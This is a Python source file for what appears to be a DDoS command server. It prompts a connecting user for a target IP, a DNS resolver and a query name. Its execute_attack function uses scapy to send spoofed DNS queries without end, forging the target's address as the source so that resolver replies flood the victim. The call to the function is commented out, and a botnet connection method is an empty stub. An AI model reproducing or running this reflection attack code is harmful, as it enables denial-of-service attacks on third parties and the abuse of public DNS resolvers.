import socket
from scapy.all import *
import threading

class Server:
    
    host: str
    port: int
    botnets: list
    
    def __init__(self, host: str, port: int) -> None:
        self.host = host
        self.port = port
        botnet_thread = Thread(target=self.botnetConn)
        botnet_thread.start()
    
    def start_server(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind((self.host, self.port))
        s.listen(1)
        while True:
            soc, _ = s.accept()
            soc.send("Connection established.\n".encode())

            soc.send("Write target IP:\n".encode())
            target_IP = soc.recv(1024)
            if not self.isIPv4(target_IP):
                soc.send("Invalid IP, closing connection.\n".encode())
                soc.shutdown(socket.SHUT_RDWR)
                soc.close()
                continue

            soc.send("Write DNS server/resolver IP to use:\n".encode())
            resolver_IP = soc.recv(1024)
            if not self.isIPv4(resolver_IP):
                soc.send("Invalid IP, closing connection.\n".encode())
                soc.shutdown(socket.SHUT_RDWR)
                soc.close()
                continue

            soc.send("Write query name to use:\n".encode())
            query = soc.recv(1024)


            #execute_attack(target_IP, resolver_IP, query)



    def execute_attack(zelf, target_IP, resolver, query):
            while True:
                packet = IP(src=target_IP.decode(), dst=resolver.decode()) / \
                        UDP(dport=(53)) / \
                        DNS(qd=DNSQR(qname=query.decode()))

                send(packet, verbose=True)


    def isIPv4(self, ip: bytes) -> bool:
        try:
            socket.inet_aton(ip.decode().strip())
            return True
        except (UnicodeDecodeError, socket.error):
            return False


    def botnetConn(self):
        pass